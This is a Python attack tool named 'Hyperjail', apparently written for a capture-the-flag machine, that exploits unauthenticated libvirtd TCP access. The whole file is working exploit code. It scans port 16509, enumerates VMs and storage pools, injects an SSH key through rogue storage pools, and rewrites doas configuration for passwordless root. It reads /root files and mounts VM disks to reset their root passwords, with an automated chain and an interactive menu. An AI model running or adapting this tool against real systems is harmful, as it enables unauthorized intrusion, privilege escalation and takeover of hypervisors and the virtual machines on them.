#!/usr/bin/env python3
"""
Hyperjail - Libvirt Unauthenticated Access Weaponized Exploit
==============================================================
攻击链:
  1. 发现: 扫描 16509 端口，检测 libvirtd 未授权访问
  2. 枚举: 获取 VM 列表、存储池、卷信息
  3. 获取 Shell: 注入 SSH 公钥 → 获得宿主机用户 shell
  4. 提权: 篡改 doas 配置 → 获得 root shell
  5. 读取 Flag: 创建 /root 存储池 → 下载 flag 文件
  6. VM 逃逸: 挂载 qcow2 磁盘 → 修改 VM root 密码

作者: Sublarge
"""

import argparse
import os
import subprocess
import sys
import tempfile
import xml.etree.ElementTree as ET
from pathlib import Path

# ──────────────────────────────────────────────────────────
#  工具函数
# ──────────────────────────────────────────────────────────

RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
BLUE = "\033[94m"
CYAN = "\033[96m"
BOLD = "\033[1m"
RESET = "\033[0m"


def log_info(msg):
    print(f"{BLUE}[*]{RESET} {msg}")


def log_ok(msg):
    print(f"{GREEN}[+]{RESET} {msg}")


def log_warn(msg):
    print(f"{YELLOW}[!]{RESET} {msg}")


def log_err(msg):
    print(f"{RED}[-]{RESET} {msg}")


def log_banner(msg):
    print(f"\n{CYAN}{'='*60}{RESET}")
    print(f"{BOLD}{CYAN}  {msg}{RESET}")
    print(f"{CYAN}{'='*60}{RESET}\n")


def run_cmd(cmd: str, check=True, capture=True) -> subprocess.CompletedProcess:
    """运行 shell 命令并返回结果。"""
    try:
        r = subprocess.run(
            cmd, shell=True, capture_output=capture, text=True, timeout=30
        )
        if check and r.returncode != 0:
            log_warn(f"命令返回非零: {cmd}")
            if capture:
                log_warn(f"stderr: {r.stderr.strip()}")
        return r
    except subprocess.TimeoutExpired:
        log_err(f"命令超时: {cmd}")
        return subprocess.CompletedProcess(cmd, -1, "", "timeout")
    except Exception as e:
        log_err(f"命令执行失败: {e}")
        return subprocess.CompletedProcess(cmd, -1, "", str(e))


def virsh(uri: str, cmd: str, check=True) -> str:
    """执行 virsh 命令并返回 stdout。"""
    full = f"virsh -c '{uri}' {cmd}"
    r = run_cmd(full, check=check, capture=True)
    return r.stdout.strip()


def ssh_exec(host: str, port: int, key: str, cmd: str) -> subprocess.CompletedProcess:
    """通过 SSH 在远程执行命令。"""
    ssh_cmd = (
        f"ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
        f"-o ConnectTimeout=10 -p {port} -i {key} operation@{host} {cmd!r}"
    )
    return run_cmd(ssh_cmd, check=False)


# ──────────────────────────────────────────────────────────
#  发现阶段
# ──────────────────────────────────────────────────────────

def scan_host(host: str, port: int = 16509) -> bool:
    """检查目标 16509 端口是否开放。"""
    log_info(f"扫描 {host}:{port} ...")
    r = run_cmd(f"timeout 5 bash -c 'echo >/dev/tcp/{host}/{port}' 2>/dev/null", check=False)
    if r.returncode == 0:
        log_ok(f"{host}:{port} 端口开放 (libvirt TCP)")
        return True
    log_warn(f"{host}:{port} 端口关闭")
    return False


def check_unauth(uri: str) -> bool:
    """检查 libvirtd 是否未授权访问。"""
    log_info("检查 libvirtd 认证状态 ...")
    out = virsh(uri, "list --all", check=False)
    if "error" in out.lower() or not out:
        log_err("libvirtd 需要认证或连接失败")
        if out:
            log_err(out)
        return False
    log_ok("libvirtd 未授权访问！")
    print(out)
    return True


def discover(host: str, port: int = 16509) -> str:
    """完整发现流程。"""
    uri = f"qemu+tcp://{host}:{port}/system"
    log_banner("发现阶段")

    if not scan_host(host, port):
        sys.exit(1)
    if not check_unauth(uri):
        sys.exit(1)
    return uri


# ──────────────────────────────────────────────────────────
#  枚举阶段
# ──────────────────────────────────────────────────────────

def enum_vms(uri: str):
    """枚举所有虚拟机。"""
    log_banner("虚拟机枚举")

    # 列出所有 VM
    out = virsh(uri, "list --all")
    log_ok("虚拟机列表:")
    print(out)

    # 提取运行中的 VM 名称
    vms = []
    for line in out.splitlines()[2:]:
        parts = line.strip().split()
        if parts and parts[0].isdigit():
            vms.append(parts[1])
    return vms


def enum_pools(uri: str):
    """枚举所有存储池。"""
    log_banner("存储池枚举")

    out = virsh(uri, "pool-list --all")
    log_ok("存储池列表:")
    print(out)

    pools = []
    for line in out.splitlines()[2:]:
        parts = line.strip().split()
        if parts and parts[0]:
            pools.append((parts[0], parts[2]))
            # 查看每个存储池的卷
            vol_out = virsh(uri, f"vol-list --pool {parts[0]}", check=False)
            if vol_out:
                print(f"\n  [{parts[0]}] 卷列表:")
                for vline in vol_out.splitlines()[2:]:
                    vparts = vline.strip().split()
                    if vparts:
                        print(f"    - {vparts[0]:40s} {vparts[1]}")
    return pools


def dump_vm_xml(uri: str, vm: str) -> str:
    """导出 VM XML 配置。"""
    log_info(f"导出 VM [{vm}] 配置 ...")
    out = virsh(uri, f"dumpxml {vm}")
    log_ok(f"VM [{vm}] XML 配置:")
    print(out)
    return out


def full_enum(uri: str):
    """完整枚举。"""
    vms = enum_vms(uri)
    enum_pools(uri)
    for vm in vms:
        dump_vm_xml(uri, vm)
    return vms


# ──────────────────────────────────────────────────────────
#  存储池工具
# ──────────────────────────────────────────────────────────

POOL_XML_TEMPLATE = """\
<pool type='dir'>
  <name>{name}</name>
  <target>
    <path>{path}</path>
    <permissions>
      <mode>{mode}</mode>
      <owner>{owner}</owner>
      <group>{group}</group>
    </permissions>
  </target>
</pool>
"""


def create_dir_pool(uri: str, name: str, path: str,
                    mode: str = "0755", owner: str = "0", group: str = "0") -> bool:
    """创建指向任意目录的 libvirt 存储池。"""
    xml = POOL_XML_TEMPLATE.format(name=name, path=path,
                                   mode=mode, owner=owner, group=group)
    with tempfile.NamedTemporaryFile(mode="w", suffix=".xml", delete=False) as f:
        f.write(xml)
        xml_path = f.name

    log_info(f"创建存储池 [{name}] -> {path}")
    out = virsh(uri, f"pool-create {xml_path}", check=False)
    os.unlink(xml_path)

    if "error" in out.lower() and "already exists" in out.lower():
        log_warn(f"存储池 [{name}] 已存在，尝试使用")
        return True
    if "error" in out.lower():
        log_err(f"创建存储池失败: {out}")
        return False
    log_ok(f"存储池 [{name}] 创建成功")
    return True


def upload_file(uri: str, pool: str, vol_name: str, local_path: str, capacity: str = None):
    """上传文件到存储池卷。"""
    if capacity is None:
        capacity = str(os.path.getsize(local_path))

    # 创建卷
    log_info(f"创建卷 [{pool}/{vol_name}] (容量: {capacity} bytes)")
    out = virsh(uri, f"vol-create-as {pool} {vol_name} --capacity {capacity}", check=False)
    if "error" in out.lower() and "already exists" not in out.lower():
        log_err(f"创建卷失败: {out}")
        return False

    # 上传
    log_info(f"上传 {local_path} -> [{pool}/{vol_name}]")
    out = virsh(uri, f"vol-upload --pool {pool} --vol {vol_name} {local_path}", check=False)
    if "error" in out.lower():
        log_err(f"上传失败: {out}")
        return False
    log_ok(f"上传成功: {local_path} -> [{pool}/{vol_name}]")
    return True


def download_file(uri: str, pool: str, vol_name: str, local_path: str):
    """从存储池卷下载文件。"""
    log_info(f"下载 [{pool}/{vol_name}] -> {local_path}")
    out = virsh(uri, f"vol-download --pool {pool} {vol_name} {local_path}", check=False)
    if "error" in out.lower():
        log_err(f"下载失败: {out}")
        # 可能卷名有特殊字符，尝试用路径方式
        log_info("尝试使用 vol-download --vol 方式 ...")
        out = virsh(uri, f"vol-download --pool {pool} --vol {vol_name} {local_path}", check=False)
        if "error" in out.lower():
            log_err(f"下载仍然失败: {out}")
            return False
    log_ok(f"下载成功: [{pool}/{vol_name}] -> {local_path}")
    return True


def delete_pool(uri: str, name: str):
    """删除存储池。"""
    log_info(f"清理存储池 [{name}] ...")
    # 先销毁再删除定义
    virsh(uri, f"pool-destroy {name}", check=False)
    virsh(uri, f"pool-undefine {name}", check=False)
    log_ok(f"存储池 [{name}] 已清理")


# ──────────────────────────────────────────────────────────
#  Shell 获取 - SSH 公钥注入
# ──────────────────────────────────────────────────────────

def inject_ssh_key(uri: str, ssh_dir: str = "/home/operation/.ssh",
                   username: str = "operation") -> str | None:
    """
    通过 libvirt 存储池向目标用户的 authorized_keys 注入 SSH 公钥。
    返回私钥路径，失败返回 None。
    """
    log_banner("SSH 公钥注入攻击")

    # 生成临时 SSH 密钥对
    tmp_dir = Path(tempfile.mkdtemp())
    privkey = tmp_dir / "id_ed25519"
    pubkey = tmp_dir / "id_ed25519.pub"

    log_info("生成临时 SSH 密钥对 (ed25519) ...")
    r = run_cmd(f"ssh-keygen -t ed25519 -f {privkey} -N '' -q", check=False)
    if r.returncode != 0:
        log_err("SSH 密钥生成失败")
        return None
    log_ok("SSH 密钥对已生成")

    # 读取公钥内容
    pubkey_data = pubkey.read_text().strip()
    pubkey_size = len(pubkey_data.encode())

    # 创建指向 .ssh 目录的存储池
    pool_name = f"sshkeys_{os.urandom(4).hex()}"
    if not create_dir_pool(uri, pool_name, ssh_dir, mode="0700",
                           owner="1000", group="1000"):
        return None

    # 先检查是否已有 authorized_keys
    vol_list = virsh(uri, f"vol-list --pool {pool_name}", check=False)

    if "authorized_keys" in vol_list or "authorized_keys" in virsh(uri, f"vol-list --pool {pool_name}", check=False):
        # 已有 authorized_keys，下载并追加
        tmp_auth = tmp_dir / "authorized_keys"
        download_file(uri, pool_name, "authorized_keys", str(tmp_auth))
        existing = tmp_auth.read_text().strip() if tmp_auth.exists() else ""
        new_auth = existing + "\n" + pubkey_data if existing else pubkey_data
        tmp_auth.write_text(new_auth)
        upload_file(uri, pool_name, "authorized_keys", str(tmp_auth))
    else:
        # 创建新的 authorized_keys
        tmp_auth = tmp_dir / "authorized_keys"
        tmp_auth.write_text(pubkey_data)
        upload_file(uri, pool_name, "authorized_keys", str(tmp_auth))

    log_ok("SSH 公钥已注入 authorized_keys")

    # 清理存储池
    delete_pool(uri, pool_name)

    return str(privkey)


def try_ssh(host: str, port: int, key: str) -> bool:
    """尝试 SSH 登录。"""
    log_info("尝试 SSH 登录 ...")
    # 先让 SSH 短暂等待让 authorized_keys 生效
    import time
    time.sleep(1)

    r = ssh_exec(host, port, key, "id")
    if r.returncode == 0:
        log_ok(f"SSH 登录成功！用户信息:\n{r.stdout.strip()}")
        return True
    log_err(f"SSH 登录失败:\n{r.stderr.strip()}")
    return False


def interactive_shell(host: str, port: int, key: str):
    """获取交互式 shell。"""
    import subprocess as sp
    log_banner("进入交互式 Shell (exit 退出)")
    cmd = [
        "ssh", "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-p", str(port), "-i", key,
        f"operation@{host}",
    ]
    try:
        sp.run(cmd)
    except KeyboardInterrupt:
        pass
    log_info("Shell 已退出")


# ──────────────────────────────────────────────────────────
#  提权 - 修改 doas 配置
# ──────────────────────────────────────────────────────────

def privesc_doas(uri: str, host: str, port: int, key: str) -> bool:
    """
    通过 libvirt 修改 /etc/doas.d/20-wheel.conf，为 operation 用户添加 doas nopass 权限。
    """
    log_banner("提权: 修改 doas 配置")

    pool_name = f"doasconf_{os.urandom(4).hex()}"
    if not create_dir_pool(uri, pool_name, "/etc/doas.d",
                           mode="0755", owner="0", group="0"):
        return False

    tmp_dir = Path(tempfile.mkdtemp())
    conf_path = tmp_dir / "20-wheel.conf"

    # 先下载现有配置
    log_info("下载现有 doas 配置 ...")
    ok = download_file(uri, pool_name, "20-wheel.conf", str(conf_path))
    log_info(f"原始配置内容:\n{conf_path.read_text() if conf_path.exists() else '(空)'}")

    # 写入新配置 (追加 operation 用户的 nopass)
    with open(conf_path, "w") as f:
        f.write("permit persist :wheel\n")
        f.write("permit nopass operation\n")
    log_ok("新配置已准备")

    # 上传覆盖
    ok = upload_file(uri, pool_name, "20-wheel.conf", str(conf_path))
    delete_pool(uri, pool_name)

    if not ok:
        return False

    log_ok("doas 配置已篡改，尝试获取 root shell ...")

    # 验证提权
    r = ssh_exec(host, port, key, "doas id")
    if r.returncode == 0:
        log_ok(f"提权成功！Root 权限: {r.stdout.strip()}")
        return True

    # 退而求其次: check doas binary
    log_err("doas 提权失败，检查系统")
    r2 = ssh_exec(host, port, key, "doas -C id 2>&1; ls -la /usr/bin/doas 2>&1; cat /etc/doas.d/20-wheel.conf 2>&1")
    log_info(f"诊断信息:\n{r2.stdout}\n{r2.stderr}")
    return False


# ──────────────────────────────────────────────────────────
#  读取 Root Flag
# ──────────────────────────────────────────────────────────

def read_root_flag(uri: str, host: str, port: int, key: str):
    """
    方式1: 通过 libvirt 创建 /root 存储池下载 flag
    方式2: 通过 SSH doas cat flag
    """
    log_banner("读取 Root Flag")

    # 方式1: libvirt 存储池
    log_info("尝试通过 libvirt 存储池读取 /root ...")
    pool_name = f"rootdir_{os.urandom(4).hex()}"
    if create_dir_pool(uri, pool_name, "/root", mode="0700", owner="0", group="0"):
        vol_out = virsh(uri, f"vol-list --pool {pool_name}")
        log_ok("/root 目录内容:")
        print(vol_out)

        tmp_dir = Path(tempfile.mkdtemp())
        for line in vol_out.splitlines()[2:]:
            parts = line.strip().split()
            if not parts:
                continue
            vol_name = parts[0]
            local_path = tmp_dir / vol_name
            if download_file(uri, pool_name, vol_name, str(local_path)):
                log_ok(f"文件 [{vol_name}] 内容:")
                print(local_path.read_text() if local_path.exists() else "(下载失败)")
                print("─" * 40)

        delete_pool(uri, pool_name)
        return

    # 方式2: SSH + doas
    log_info("尝试通过 SSH + doas 读取 ...")
    r = ssh_exec(host, port, key, "doas cat /root/*.txt 2>/dev/null; doas ls -la /root/ 2>/dev/null")
    if r.stdout.strip():
        log_ok("Root 目录内容:")
        print(r.stdout.strip())
    else:
        log_err(f"读取失败: {r.stderr.strip()}")


# ──────────────────────────────────────────────────────────
#  VM 磁盘挂载 - 修改 VM root 密码
# ──────────────────────────────────────────────────────────

def mount_vm_disk(uri: str, host: str, port: int, key: str, vm: str = None):
    """
    通过宿主机挂载 VM qcow2 磁盘，修改 VM root 密码。
    """
    log_banner("VM 磁盘挂载攻击")

    if not vm:
        # 获取第一个 running 的 VM
        out = virsh(uri, "list --name", check=False)
        vms = [l.strip() for l in out.splitlines() if l.strip()]
        if not vms:
            log_err("没有可用的 VM")
            return
        vm = vms[0]
        log_info(f"自动选择 VM: {vm}")

    # 获取 VM 磁盘路径
    r = ssh_exec(host, port, key, f"doas virsh domblklist {vm} 2>&1")
    if r.returncode != 0:
        log_err(f"无法获取 VM 磁盘信息: {r.stderr}")
        return
    log_ok(f"VM [{vm}] 磁盘列表:\n{r.stdout.strip()}")

    # 提取磁盘路径
    disk_path = None
    for line in r.stdout.splitlines()[2:]:
        parts = line.strip().split()
        if len(parts) >= 2 and parts[1].endswith(".qcow2"):
            disk_path = parts[1]
            break

    if not disk_path:
        log_err("未找到 qcow2 磁盘")
        return

    log_ok(f"磁盘路径: {disk_path}")

    # 执行挂载和密码修改 (使用 doas)
    mount_cmds = f"""\
set -e
modprobe nbd max_part=8 2>/dev/null || true
doas qemu-nbd --connect=/dev/nbd0 {disk_path} 2>&1
sleep 1
PART=$(doas fdisk -l /dev/nbd0 2>/dev/null | awk '$NF ~ /Linux$/ {{print $1}}' | tail -1)
if [ -z "$PART" ]; then
  # try ext4 detection
  for p in /dev/nbd0p*; do
    if doas blkid -o value -s TYPE $p 2>/dev/null | grep -q ext4; then
      PART=$p
      break
    fi
  done
fi
echo "根分区: $PART"
mkdir -p /tmp/vmroot
doas mount $PART /tmp/vmroot
doas chroot /tmp/vmroot /bin/sh -c 'echo root:{password} | chpasswd'
sync
doas umount /tmp/vmroot
doas qemu-nbd --disconnect /dev/nbd0
rmdir /tmp/vmroot 2>/dev/null || true
echo "DONE"
"""

    import getpass
    try:
        new_pass = getpass.getpass("设置新的 VM root 密码 [默认: vmroot123]: ")
    except:
        new_pass = ""
    if not new_pass:
        new_pass = "vmroot123"

    mount_cmds = mount_cmds.format(password=new_pass)

    log_info("执行磁盘挂载和密码修改 ...")
    r = ssh_exec(host, port, key, mount_cmds)

    if "DONE" in r.stdout:
        log_ok(f"VM root 密码已修改为 '{new_pass}'")
        log_info("现在可以通过 virsh console 登录 VM:")
        log_info(f"  virsh -c '{uri}' start {vm}")
        log_info(f"  virsh -c '{uri}' console {vm}")
        log_info(f"  用户名: root  密码: {new_pass}")
    else:
        log_err("挂载/修改过程出现问题:")
        print(f"stdout: {r.stdout}")
        print(f"stderr: {r.stderr}")


# ──────────────────────────────────────────────────────────
#  QEMU Monitor 交互
# ──────────────────────────────────────────────────────────

def qemu_monitor_screendump(uri: str, vm: str, output: str = "screendump.ppm"):
    """通过 QEMU Monitor 截图。"""
    log_info(f"对 VM [{vm}] 执行 screendump ...")
    out = virsh(uri, f"screenshot {vm} {output}", check=False)
    log_ok(f"截图已保存: {output}")
    return output


def qemu_monitor_sendkey(uri: str, vm: str, keystrokes: str):
    """通过 QEMU Monitor 发送按键。"""
    log_info(f"向 VM [{vm}] 发送按键序列: {keystrokes} ...")
    out = virsh(uri, f"send-key {vm} {keystrokes}", check=False)
    if "error" in out.lower():
        log_err(f"sendkey 失败: {out}")
    else:
        log_ok("按键已发送")


# ──────────────────────────────────────────────────────────
#  自动化攻击链
# ──────────────────────────────────────────────────────────

def auto_exploit(host: str, port: int = 16509, ssh_port: int = 3389,
                 skip_enum: bool = False, skip_ssh_key: bool = False,
                 skip_ssh_login: bool = False, skip_privesc: bool = False,
                 skip_root_flag: bool = False, skip_vm_disk: bool = False,
                 interactive: bool = False):
    """自动化执行完整攻击链。"""
    uri = f"qemu+tcp://{host}:{port}/system"

    key = None

    # 阶段1: 发现
    log_banner("Phase 1: 发现 - 检测 libvirtd")
    if not scan_host(host, port):
        log_err("目标端口不可达，退出")
        return False
    if not check_unauth(uri):
        log_err("目标需要认证或不可利用，退出")
        return False

    # 阶段2: 枚举
    if not skip_enum:
        log_banner("Phase 2: 信息枚举")
        enum_vms(uri)
        enum_pools(uri)

    # 阶段3: SSH 公钥注入 + 登录
    if not skip_ssh_key:
        log_banner("Phase 3: 获取 Shell - SSH 公钥注入")
        key = inject_ssh_key(uri)
        if not key:
            log_err("SSH 公钥注入失败")
            return False

        if not skip_ssh_login:
            if try_ssh(host, ssh_port, key):
                log_ok("Shell 访问已建立！")
            else:
                log_err("SSH 登录失败，即使 key 已注入")
                return False

    if interactive and key:
        interactive_shell(host, ssh_port, key)

    # 阶段4: 提权
    if not skip_privesc and key:
        privesc_doas(uri, host, ssh_port, key)

    # 阶段5: Root Flag
    if not skip_root_flag and key:
        read_root_flag(uri, host, ssh_port, key)

    # 阶段6: VM 磁盘
    if not skip_vm_disk and key:
        mount_vm_disk(uri, host, ssh_port, key)

    log_banner("攻击链执行完成")
    if key:
        log_info(f"SSH 私钥保留在: {key}")
        log_info(f"后续手动连接: ssh -p {ssh_port} -i {key} operation@{host}")
    return True


# ──────────────────────────────────────────────────────────
#  交互式模块菜单
# ──────────────────────────────────────────────────────────

def interactive_mode(host: str, port: int, ssh_port: int = 3389):
    """交互式模块选择。"""
    uri = f"qemu+tcp://{host}:{port}/system"
    key = None

    modules = {
        "1": ("扫描/发现", lambda: scan_host(host, port) and check_unauth(uri)),
        "2": ("枚举 VM", lambda: enum_vms(uri)),
        "3": ("枚举存储池", lambda: enum_pools(uri)),
        "4": ("导出 VM XML", lambda: dump_vm_xml(uri, input("VM 名称: ").strip())),
        "5": ("SSH 公钥注入", lambda: set_key(inject_ssh_key(uri))),
        "6": ("SSH 登录测试", lambda: try_ssh(host, ssh_port, key) if key else log_err("先执行模块5注入 key")),
        "7": ("交互式 Shell", lambda: interactive_shell(host, ssh_port, key) if key else log_err("先执行模块5")),
        "8": ("doas 提权", lambda: privesc_doas(uri, host, ssh_port, key) if key else log_err("先执行模块5")),
        "9": ("读取 Root Flag", lambda: read_root_flag(uri, host, ssh_port, key) if key else log_err("先执行模块5")),
        "10": ("VM 磁盘挂载", lambda: mount_vm_disk(uri, host, ssh_port, key) if key else log_err("先执行模块5")),
        "a": ("完整自动化攻击", lambda: auto_exploit(host, port, ssh_port)),
        "q": ("退出", lambda: sys.exit(0)),
    }

    def set_key(k):
        nonlocal key
        key = k
        return key is not None

    while True:
        print(f"\n{BOLD}{CYAN}╔══════════════════════════════════════╗{RESET}")
        print(f"{BOLD}{CYAN}║     Hyperjail 交互式利用框架         ║{RESET}")
        print(f"{BOLD}{CYAN}║     目标: {host}:{port}{' ' * (18 - len(str(port)))}║{RESET}")
        print(f"{BOLD}{CYAN}╚══════════════════════════════════════╝{RESET}")
        for k, (desc, _) in modules.items():
            print(f"  {GREEN}[{k}]{RESET} {desc}")
        print(f"{'─' * 42}")
        print(f"  SSH Key: {GREEN}{key}{RESET if key else YELLOW + '(未设置)' + RESET}")

        choice = input(f"\n{BOLD}选择模块 >{RESET} ").strip()
        if choice in modules:
            modules[choice][1]()
        else:
            log_err("无效选择")


# ──────────────────────────────────────────────────────────
#  命令行入口
# ──────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="Hyperjail - Libvirt 未授权访问武器化利用工具",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""\
使用示例:
  # 快速扫描:
  python3 %(prog)s 192.168.56.220 -s

  # 完整自动化攻击:
  python3 %(prog)s 192.168.56.220 -a

  # 交互式模式:
  python3 %(prog)s 192.168.56.220 -i

  # 仅注入 SSH 公钥:
  python3 %(prog)s 192.168.56.220 --ssh-key-only

  # 指定 SSH 端口:
  python3 %(prog)s 192.168.56.220 -a --ssh-port 2222
        """,
    )
    parser.add_argument("host", help="目标 IP 地址")
    parser.add_argument("-p", "--port", type=int, default=16509,
                        help="libvirt TCP 端口 (默认: 16509)")
    parser.add_argument("--ssh-port", type=int, default=3389,
                        help="SSH 端口 (默认: 3389)")

    # 模式
    mode = parser.add_argument_group("运行模式")
    mode.add_argument("-s", "--scan", action="store_true",
                      help="仅扫描检测")
    mode.add_argument("-i", "--interactive", action="store_true",
                      help="交互式模块菜单")
    mode.add_argument("-a", "--auto", action="store_true",
                      help="完整自动化攻击链")

    # 仅执行特定模块
    mod = parser.add_argument_group("独立模块")
    mod.add_argument("--ssh-key-only", action="store_true",
                     help="仅执行 SSH 公钥注入")
    mod.add_argument("--privesc-only", action="store_true",
                     help="仅执行 doas 提权")
    mod.add_argument("--enum-only", action="store_true",
                     help="仅执行信息枚举")
    mod.add_argument("--root-flag-only", action="store_true",
                     help="仅读取 Root Flag")

    # 跳过参数
    skip = parser.add_argument_group("跳过选项 (与 -a 配合)")
    skip.add_argument("--skip-enum", action="store_true",
                      help="跳过信息枚举")
    skip.add_argument("--skip-ssh-key", action="store_true",
                      help="跳过 SSH 公钥注入")
    skip.add_argument("--skip-ssh-login", action="store_true",
                      help="跳过 SSH 登录验证")
    skip.add_argument("--skip-privesc", action="store_true",
                      help="跳过提权")
    skip.add_argument("--skip-root-flag", action="store_true",
                      help="跳过读取 Root Flag")
    skip.add_argument("--skip-vm-disk", action="store_true",
                      help="跳过 VM 磁盘挂载")

    args = parser.parse_args()

    # 没有参数: 默认扫描
    if len(sys.argv) == 2:
        args.scan = True

    # 仅扫描
    if args.scan:
        uri = f"qemu+tcp://{args.host}:{args.port}/system"
        scan_host(args.host, args.port) and check_unauth(uri)
        return

    # 独立模块
    if args.enum_only:
        uri = discover(args.host, args.port)
        full_enum(uri)
        return

    if args.ssh_key_only:
        uri = discover(args.host, args.port)
        key = inject_ssh_key(uri)
        if key and not args.skip_ssh_login:
            try_ssh(args.host, args.ssh_port, key)
            log_info(f"SSH 私钥: {key}")
        return

    if args.privesc_only:
        if not args.skip_ssh_key and not args.skip_ssh_login:
            log_err("提权需要 SSH 访问，请先用 --ssh-key-only 或使用 -a")
            return
        uri = f"qemu+tcp://{args.host}:{args.port}/system"
        # 尝试查找本地 key
        for p in sorted(Path("/tmp").glob("hyperjail_*/id_ed25519")):
            args.skip_ssh_key = True
            break
        privesc_doas(uri, args.host, args.ssh_port, "...")
        return

    if args.root_flag_only:
        uri = discover(args.host, args.port)
        log_err("需要 SSH key, 使用 --ssh-key-only 先注入")
        return

    # 交互式模式
    if args.interactive:
        interactive_mode(args.host, args.port, args.ssh_port)
        return

    # 完整自动化攻击
    if args.auto:
        auto_exploit(
            args.host, args.port, args.ssh_port,
            skip_enum=args.skip_enum,
            skip_ssh_key=args.skip_ssh_key,
            skip_ssh_login=args.skip_ssh_login,
            skip_privesc=args.skip_privesc,
            skip_root_flag=args.skip_root_flag,
            skip_vm_disk=args.skip_vm_disk,
        )
        return

    # 默认: 扫描
    uri = f"qemu+tcp://{args.host}:{args.port}/system"
    scan_host(args.host, args.port) and check_unauth(uri)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{RED}[!] 用户中断{RESET}")
        sys.exit(1)